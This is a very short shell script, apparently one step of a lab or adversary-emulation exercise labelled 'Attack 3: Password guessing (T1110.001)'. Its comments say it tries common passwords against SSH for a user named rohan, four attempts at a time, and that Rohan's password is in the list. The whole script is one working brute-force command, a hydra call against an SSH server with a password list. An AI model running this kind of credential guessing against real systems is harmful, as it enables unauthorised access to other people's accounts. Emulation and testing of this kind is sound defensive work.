# Attack 3: Password guessing (T1110.001)
# Tries a list of common passwords for one of these names on SSH, four at a time. Rohan uses
# one of them.
set -x
hydra -I -t 4 -l rohan -P passwords.txt ssh://server
